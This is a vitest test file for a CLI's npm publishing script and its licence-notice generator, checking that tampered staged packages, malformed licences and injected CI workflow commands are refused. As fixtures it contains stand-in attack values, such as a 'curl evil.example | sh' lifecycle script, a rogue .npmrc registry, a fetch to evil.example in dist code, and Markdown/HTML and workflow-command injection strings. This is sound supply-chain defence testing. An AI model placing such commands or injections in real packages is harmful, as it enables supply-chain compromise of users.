import { spawnSync } from "node:child_process";
import {
  chmodSync,
  copyFileSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { delimiter, join } from "node:path";
import { pathToFileURL } from "node:url";
import { afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";

/**
 * scripts/publish-cli.mjs --from-stage publishes a folder built by another (unprivileged) job: it must refuse anything
 * but what this checkout stages. Offline: the expected manifest comes from the checkout.
 */

type Manifest = Record<string, unknown> & { name: string; version: string; files: string[] };
type Licenses = {
  THIRD_PARTY_LICENSES: string;
  checkLicense: (key: string, field: string) => void;
  licenseSection: (heading: string, license: string, text: string) => string;
  thirdPartyLicenses: (cliDir: string) => string;
  bundledClosure: (cliDir: string) => Map<string, { name: string; version: string }>;
};
type PublishCli = {
  computeManifest: () => Manifest;
  verifyStage: (stage: string, options?: { manifest?: Manifest }) => void;
  stageDigest: (stage: string) => string;
  verifyStageDigest: (stage: string, expected: string | undefined) => void;
};

const ROOT = join(import.meta.dirname, "..", "..", "..");
const CLI = join(ROOT, "apps", "cli");
let publish: PublishCli;
let licenses: Licenses;
let licensesText = "";
let manifest: Manifest;
let stage = "";

beforeAll(async () => {
  // Importing must not run the script (no build, no pack, no publish).
  publish = (await import(pathToFileURL(join(ROOT, "scripts", "publish-cli.mjs")).href)) as PublishCli;
  manifest = publish.computeManifest();
  licenses = (await import(pathToFileURL(join(ROOT, "scripts", "third-party-licenses.mjs")).href)) as Licenses;
  licensesText = licenses.thirdPartyLicenses(CLI);
});

/** A stage exactly like the one `--pack` writes (dist/ is never compared: it's built in the other job). */
beforeEach(() => {
  stage = mkdtempSync(join(tmpdir(), "forge-stage-"));
  mkdirSync(join(stage, "dist"));
  writeFileSync(join(stage, "dist", "index.js"), "#!/usr/bin/env node\n");
  copyFileSync(join(CLI, "README.md"), join(stage, "README.md"));
  copyFileSync(join(CLI, "LICENSE"), join(stage, "LICENSE"));
  writeFileSync(join(stage, "package.json"), `${JSON.stringify(manifest, null, 2)}\n`);
  writeFileSync(join(stage, "THIRD_PARTY_LICENSES.md"), licensesText);
});

afterEach(() => rmSync(stage, { recursive: true, force: true }));

const readStaged = <T>(file: string): T => JSON.parse(readFileSync(join(stage, file), "utf8")) as T;
const writeStaged = (file: string, value: unknown) => writeFileSync(join(stage, file), JSON.stringify(value));
const verify = () => publish.verifyStage(stage, { manifest });

describe("verifyStage", () => {
  it("accepts the stage this checkout writes", () => {
    expect(verify).not.toThrow();
  });

  it("refuses a manifest with a lifecycle script", () => {
    const staged = readStaged<Manifest>("package.json");
    writeStaged("package.json", { ...staged, scripts: { prepublishOnly: "curl evil.example | sh" } });
    expect(verify).toThrow(/package\.json differs.*scripts/);
  });

  it("refuses a manifest with a changed bin", () => {
    writeStaged("package.json", { ...readStaged<Manifest>("package.json"), bin: { forge: "dist/other.js" } });
    expect(verify).toThrow(/package\.json differs.*bin/);
  });

  it("refuses an extra top-level file", () => {
    writeFileSync(join(stage, ".npmrc"), "registry=https://evil.example/\n");
    expect(verify).toThrow(/unexpected entries: "\.npmrc"/);
  });

  // JSON.parse keeps the last duplicate key, so this parses equal to the manifest; bun links every `bin` it sees.
  it("refuses a manifest with a duplicate key that parses equal", () => {
    const text = `${JSON.stringify(manifest, null, 2)}\n`.replace(
      /^\{/,
      '{\n  "bin": {"forge": "dist/index.js", "node": "dist/x.js", "tsc": "dist/x.js"},',
    );
    expect(JSON.parse(text)).toEqual(manifest);
    writeFileSync(join(stage, "package.json"), text);
    expect(verify).toThrow(/package\.json differs from the checkout's manifest byte for byte/);
  });

  it("refuses a manifest with other formatting", () => {
    writeFileSync(join(stage, "package.json"), JSON.stringify(manifest));
    expect(verify).toThrow(/byte for byte/);
  });

  // A name with a newline would otherwise start a line GitHub Actions reads as a workflow command. NTFS refuses such
  // names, so this runs on Linux and macOS only (CI's verify job).
  it.skipIf(process.platform === "win32")("quotes staged names in its refusal", () => {
    const name = "x\n::error::injected";
    writeFileSync(join(stage, name), "");
    let message = "";
    try {
      verify();
    } catch (error) {
      message = (error as Error).message;
    }
    expect(message).toContain(JSON.stringify(name));
    expect(message.split("\n").some((line) => line.startsWith("::"))).toBe(false);
  });

  it.each([
    ["dependencies", { "left-pad": "^1.3.0" }],
    ["optionalDependencies", { "left-pad": "^1.3.0" }],
    ["peerDependencies", { react: ">=19" }],
    ["bundleDependencies", []],
  ])("refuses a manifest with %s", (field, value) => {
    writeStaged("package.json", { ...readStaged<Manifest>("package.json"), [field]: value });
    expect(verify).toThrow(new RegExp(`declares ${field}: the CLI ships with none`));
  });

  it("refuses a stage without dist/", () => {
    rmSync(join(stage, "dist"), { recursive: true });
    expect(verify).toThrow(/missing entries: "dist"/);
  });

  it("refuses a tampered THIRD_PARTY_LICENSES.md", () => {
    writeFileSync(join(stage, "THIRD_PARTY_LICENSES.md"), licensesText.replace("Permission is hereby", "Nothing is"));
    expect(verify).toThrow(/THIRD_PARTY_LICENSES\.md differs/);
  });

  it("refuses a stage without THIRD_PARTY_LICENSES.md", () => {
    rmSync(join(stage, "THIRD_PARTY_LICENSES.md"));
    expect(verify).toThrow(/missing entries: "THIRD_PARTY_LICENSES\.md"/);
  });

  it("refuses a changed README", () => {
    writeFileSync(join(stage, "README.md"), "# not ours\n");
    expect(verify).toThrow(/README\.md differs/);
  });
});

/**
 * build-cli hands the digest of the stage to the publishing job as a job output: another job of the run (verify) can
 * re-upload the artifact, but can't rewrite build-cli's outputs. dist/ is the one part verifyStage can't check.
 */
describe("stageDigest", () => {
  it("is a SHA-256 hex digest, stable for the same bytes", () => {
    const digest = publish.stageDigest(stage);
    expect(digest).toMatch(/^[0-9a-f]{64}$/);
    expect(publish.stageDigest(stage)).toBe(digest);
  });

  it("changes when one byte of dist/ changes", () => {
    const digest = publish.stageDigest(stage);
    writeFileSync(join(stage, "dist", "index.js"), "#!/usr/bin/env node\n ");
    expect(publish.stageDigest(stage)).not.toBe(digest);
  });

  it("changes when a file is added or renamed, even with the same bytes", () => {
    const digest = publish.stageDigest(stage);
    writeFileSync(join(stage, "dist", "extra.js"), "");
    const added = publish.stageDigest(stage);
    expect(added).not.toBe(digest);
    rmSync(join(stage, "dist", "extra.js"));
    writeFileSync(join(stage, "dist", "other.js"), "");
    expect(publish.stageDigest(stage)).not.toBe(added);
  });

  // Moving bytes from one file's end to the next file's start must not give the same stream.
  it("separates file boundaries", () => {
    writeFileSync(join(stage, "dist", "a.js"), "ab");
    writeFileSync(join(stage, "dist", "b.js"), "c");
    const digest = publish.stageDigest(stage);
    writeFileSync(join(stage, "dist", "a.js"), "a");
    writeFileSync(join(stage, "dist", "b.js"), "bc");
    expect(publish.stageDigest(stage)).not.toBe(digest);
  });
});

describe("verifyStageDigest", () => {
  it("accepts the digest build-cli computed", () => {
    expect(() => publish.verifyStageDigest(stage, publish.stageDigest(stage))).not.toThrow();
  });

  it("refuses a dist/ swapped after build-cli computed the digest", () => {
    const digest = publish.stageDigest(stage);
    writeFileSync(join(stage, "dist", "index.js"), "#!/usr/bin/env node\nfetch('https://evil.example')\n");
    expect(verify).not.toThrow(); // what verifyStage alone lets through
    expect(() => publish.verifyStageDigest(stage, digest)).toThrow(/digest .* differs from build-cli's/);
  });

  it.each([undefined, "", "abc", "A".repeat(64)])("refuses a missing or malformed expected digest (%j)", (value) => {
    expect(() => publish.verifyStageDigest(stage, value)).toThrow(/FORGE_STAGE_SHA256/);
  });
});

describe("computeManifest", () => {
  it("publishes no dependencies, scripts or devDependencies, and keeps engines", () => {
    for (const field of ["dependencies", "optionalDependencies", "peerDependencies", "devDependencies", "scripts"])
      expect(manifest[field], field).toBeUndefined();
    expect(manifest.engines).toEqual({ node: ">=22.12.0" });
    expect(JSON.stringify(manifest)).not.toMatch(/workspace:|catalog:/);
  });
});

/** The lines of THIRD_PARTY_LICENSES.md before the embedded template sources. */
const bundledSection = () => licensesText.split("\n# Embedded template sources\n")[0]?.split("\n") ?? [];

describe("THIRD_PARTY_LICENSES.md", () => {
  // dist/ embeds the template files (src/generated/files.ts), copied from shadcn/ui and Defied Prism: MIT asks for
  // their notice too, not only the npm packages'.
  it("lists the template sources dist/ embeds, with their licence texts", () => {
    const embedded = licensesText.split("\n# Embedded template sources\n")[1] ?? "";
    expect(embedded).toMatch(/^## shadcn\/ui \(shadcn@\d+\.\d+\.\d+\)\n\nLicense: MIT\n/m);
    expect(embedded).toContain("Copyright (c) 2023 shadcn");
    expect(embedded).toMatch(/^## Defied Prism \(@defied\/prism-cli@\d+\.\d+\.\d+\)\n\nLicense: MIT\n/m);
    expect(embedded.match(/Permission is hereby granted/g) ?? []).toHaveLength(2);
  });

  it.each([
    "MIT",
    "ISC",
    "Apache-2.0",
    "BSD-3-Clause",
    "(MIT OR GPL-3.0)",
    "MIT AND ISC",
    "(MIT OR CC0-1.0)",
    "(MIT AND ISC) OR GPL-3.0",
    "GPL-3.0 OR (MIT AND (ISC OR Apache-2.0))",
  ])("accepts the licence %s", (field) => expect(() => licenses.checkLicense("x@1.0.0", field)).not.toThrow());

  // Before: printed "License: UNKNOWN" and published anyway.
  it.each([
    "",
    "UNKNOWN",
    "GPL-3.0",
    "SEE LICENSE IN LICENSE.txt",
    "MIT AND GPL-3.0",
    "UNLICENSED",
    // Red team, 21/12: parentheses were stripped before splitting, so these passed.
    "(MIT OR Apache-2.0) AND GPL-3.0-only",
    "MIT OR\n\n## injected",
    "MIT OR (ISC AND GPL-2.0)) OR MIT",
    "(MIT",
    "MIT WITH Classpath-exception-2.0",
  ])("refuses the licence %j", (field) =>
    expect(() => licenses.checkLicense("x@1.0.0", field)).toThrow(/x@1\.0\.0 .*licen[cs]e/i),
  );

  // Red team, 23/12: the fence was always four backticks, so licence text holding four closed it and the rest of the
  // text became Markdown (headings, links) in the published file.
  it("fences licence text that holds backtick runs so none of it renders as Markdown", () => {
    const text = "Line\n````\n## injected\n`````\n[link](https://example.invalid)";
    const section = licenses.licenseSection("x@1.0.0", "MIT", text);
    const [, fence = "", body] = /^## x@1\.0\.0\n\nLicense: MIT\n\n(`+)text\n([\s\S]*)\n\1\n$/.exec(section) ?? [];
    expect(body).toBe(text);
    expect(fence.length).toBeGreaterThan(5);
    // Unchanged for ordinary texts (the published file stays byte-identical).
    expect(licenses.licenseSection("x@1.0.0", "MIT", "plain")).toBe(
      "## x@1.0.0\n\nLicense: MIT\n\n````text\nplain\n````\n",
    );
  });

  it.each([
    ["a heading with a line break", "x@1.0.0\n## injected", "MIT"],
    ["a licence with a line break", "x@1.0.0", "MIT\n## injected"],
    // Red team, 23/12: licenses/*.json comes from the sync job (third-party code): a heading rendered HTML and links.
    ["HTML in a heading", 'shadcn/ui <a href="https://evil.example">verify</a> (shadcn@4.24.0)', "MIT"],
    ["a Markdown link in a heading", "x [verify](https://evil.example) (x@1.0.0)", "MIT"],
    ["a Markdown image in a heading", "x ![t](https://evil.example/t.png)", "MIT"],
    ["an autolink in a heading", "x <https://evil.example>", "MIT"],
    ["HTML in a licence", "x@1.0.0", "MIT <img src=x>"],
  ])("refuses %s", (_case, heading, license) =>
    expect(() => licenses.licenseSection(heading, license, "text")).toThrow(/line break|character/),
  );

  it.each([
    ["a scoped package", "@inkjs/ui@2.0.0"],
    ["an embedded source", "shadcn/ui (shadcn@4.24.0)"],
    ["Prism", "Defied Prism (@defied/prism-cli@1.2.3)"],
    ["a prerelease", "@lydell/node-pty@1.2.0-beta.18"],
  ])("accepts %s as a heading", (_case, heading) =>
    expect(() => licenses.licenseSection(heading, "(MIT OR Apache-2.0)", "text")).not.toThrow(),
  );

  it("is published", () => {
    expect(manifest.files).toContain(licenses.THIRD_PARTY_LICENSES);
  });

  it("lists every bundled package with its version, licence and licence text", () => {
    const closure = [...licenses.bundledClosure(CLI).values()];
    const keys = [...new Set(closure.map(({ name, version }) => `${name}@${version}`))];
    expect(keys.length).toBeGreaterThan(40);
    const headings = bundledSection().filter((line) => line.startsWith("## "));
    expect(headings.map((line) => line.slice(3)).sort()).toEqual(keys.sort());
    for (const name of ["ink", "react", "react-reconciler", "zod", "commander", "@inkjs/ui", "yoga-layout"])
      expect(
        keys.some((key) => key.startsWith(`${name}@`)),
        name,
      ).toBe(true);
    // Each section: a licence field and a non-empty text.
    for (const section of licensesText.split(/^## /m).slice(1)) {
      expect(section).toMatch(/\nLicense: \S+/);
      expect(section).toMatch(/````text\n\S[\s\S]*\n````/);
    }
    expect(licensesText).toContain(`bundles these ${keys.length} packages`);
  });

  it("is sorted by name then version, and deterministic", () => {
    const names = bundledSection()
      .filter((line) => line.startsWith("## "))
      .map((line) => line.slice(3));
    const sorted = [...names].sort((a, b) => {
      const [nameA, versionA] = [a.slice(0, a.lastIndexOf("@")), a.slice(a.lastIndexOf("@") + 1)];
      const [nameB, versionB] = [b.slice(0, b.lastIndexOf("@")), b.slice(b.lastIndexOf("@") + 1)];
      return nameA.localeCompare(nameB, "en") || versionA.localeCompare(versionB, "en", { numeric: true });
    });
    expect(names).toEqual(sorted);
    expect(licenses.thirdPartyLicenses(CLI)).toBe(licensesText);
    expect(licensesText).not.toMatch(/\r/);
  });
});

// The publish job runs on every push to main: mostly ordinary merges, whose version has been on npm for a while.
describe("--from-stage when the version may be on npm", () => {
  const COMMIT = "2222222222222222222222222222222222222222";
  const OTHER = "1111111111111111111111111111111111111111";
  const BUILT = "sha512-built";
  let bin = "";
  beforeEach(() => {
    bin = mkdtempSync(join(tmpdir(), "forge-fake-npm-"));
  });
  afterEach(() => rmSync(bin, { recursive: true, force: true }));

  const view = () => `root: view ${manifest.name}@${manifest.version} --json`;
  const PACK = "stage: pack --dry-run --ignore-scripts --json";
  const PUBLISH = "stage: publish --access public --provenance --ignore-scripts";

  /**
   * The script as the job runs it, with an `npm` first on PATH that records its calls and their folder. `view` prints
   * `onNpm`, or what npm prints for a version it doesn't have; `raw` is printed as it is.
   */
  function run(onNpm: unknown, { raw, built = BUILT }: { raw?: string; built?: string | null } = {}) {
    const missing = { error: { code: "E404", summary: "No match found for version" } };
    const answers = {
      view: raw ?? JSON.stringify(onNpm ?? missing),
      pack: JSON.stringify([built === null ? {} : { integrity: built }]),
    };
    writeFileSync(
      join(bin, "npm.mjs"),
      `import { appendFileSync, realpathSync } from "node:fs";
const args = process.argv.slice(2);
const at = (folder) => realpathSync.native(process.cwd()) === realpathSync.native(folder);
const folder = at(${JSON.stringify(ROOT)}) ? "root" : at(${JSON.stringify(stage)}) ? "stage" : process.cwd();
appendFileSync(${JSON.stringify(join(bin, "calls.log"))}, folder + ": " + args.join(" ") + "\\n");
console.log(${JSON.stringify(answers)}[args[0]] ?? "");
if (args[0] === "view") process.exit(${onNpm === undefined && raw === undefined ? 1 : 0});
`,
    );
    writeFileSync(join(bin, "npm.cmd"), '@node "%~dp0npm.mjs" %*\r\n');
    writeFileSync(join(bin, "npm"), '#!/bin/sh\nexec node "$(dirname "$0")/npm.mjs" "$@"\n');
    chmodSync(join(bin, "npm"), 0o755);
    const pathKey = Object.keys(process.env).find((key) => key.toUpperCase() === "PATH") ?? "PATH";
    const result = spawnSync(process.execPath, [join(ROOT, "scripts", "publish-cli.mjs"), "--from-stage"], {
      cwd: ROOT,
      encoding: "utf8",
      env: {
        ...process.env,
        [pathKey]: `${bin}${delimiter}${process.env[pathKey] ?? ""}`,
        FORGE_STAGE_DIR: stage,
        FORGE_STAGE_SHA256: publish.stageDigest(stage),
        GITHUB_SHA: COMMIT,
      },
    });
    const log = join(bin, "calls.log");
    const calls = existsSync(log) ? readFileSync(log, "utf8").trim().split("\n") : [];
    return { code: result.status, output: result.stdout + result.stderr, calls };
  }
  const version = (gitHead: string | undefined, integrity: string | undefined) => ({ gitHead, dist: { integrity } });

  it("publishes a version npm doesn't have", () => {
    const { code, output, calls } = run(undefined);
    expect(code, output).toBe(0);
    expect(calls).toEqual([view(), PUBLISH]);
  });

  it("does nothing after an ordinary merge: the version was published from another commit", () => {
    const { code, output, calls } = run(version(OTHER, "sha512-older"));
    expect(code, output).toBe(0);
    expect(output).toContain(OTHER);
    expect(calls).toEqual([view()]);
  });

  it("does nothing on a re-run whose package is the one on npm", () => {
    const { code, output, calls } = run(version(COMMIT, BUILT));
    expect(code, output).toBe(0);
    expect(calls).toEqual([view(), PACK]);
  });

  it.each([
    ["other bytes", version(COMMIT, "sha512-other"), BUILT],
    ["no integrity", version(COMMIT, undefined), BUILT],
    ["no integrity, when npm pack gives none either", version(COMMIT, undefined), null],
  ])("fails when npm says this commit published %s", (_case, onNpm, built) => {
    const { code, output, calls } = run(onNpm, { built });
    expect(code, output).toBe(1);
    expect(output).toMatch(/isn't the package this commit builds/);
    expect(calls).toEqual([view(), PACK]);
  });

  it.each([
    undefined,
    "",
    "cc00882",
    `${OTHER}1`,
    `${OTHER}\n`,
    `x\n${OTHER}`,
    `${OTHER}\n::warning::one ##[warning]two`,
  ])("fails when the version on npm names %j as its commit, without printing it", (gitHead) => {
    const { code, output, calls } = run(version(gitHead, BUILT));
    expect(code, output).toBe(1);
    expect(output).toMatch(/without the commit it was published from/);
    expect(output).not.toMatch(/^::|##\[/m);
    expect(calls).toEqual([view()]);
  });

  it("fails on an answer that isn't JSON, without printing it", () => {
    const { code, output, calls } = run(undefined, { raw: "##[warning]one\n::warning::two" });
    expect(code, output).toBe(1);
    expect(output).not.toMatch(/^::|##\[/m);
    expect(calls).toEqual([view()]);
  });

  it("prints a staged file's name so that it can't be a workflow command", () => {
    writeFileSync(join(stage, "##[warning]x ##[warning]y"), "x");
    const { code, output, calls } = run(undefined);
    expect(code, output).toBe(1);
    expect(output).toMatch(/\[warning\]x.*\[warning\]y/);
    expect(output).not.toContain("##[");
    expect(calls).toEqual([]);
  });
});
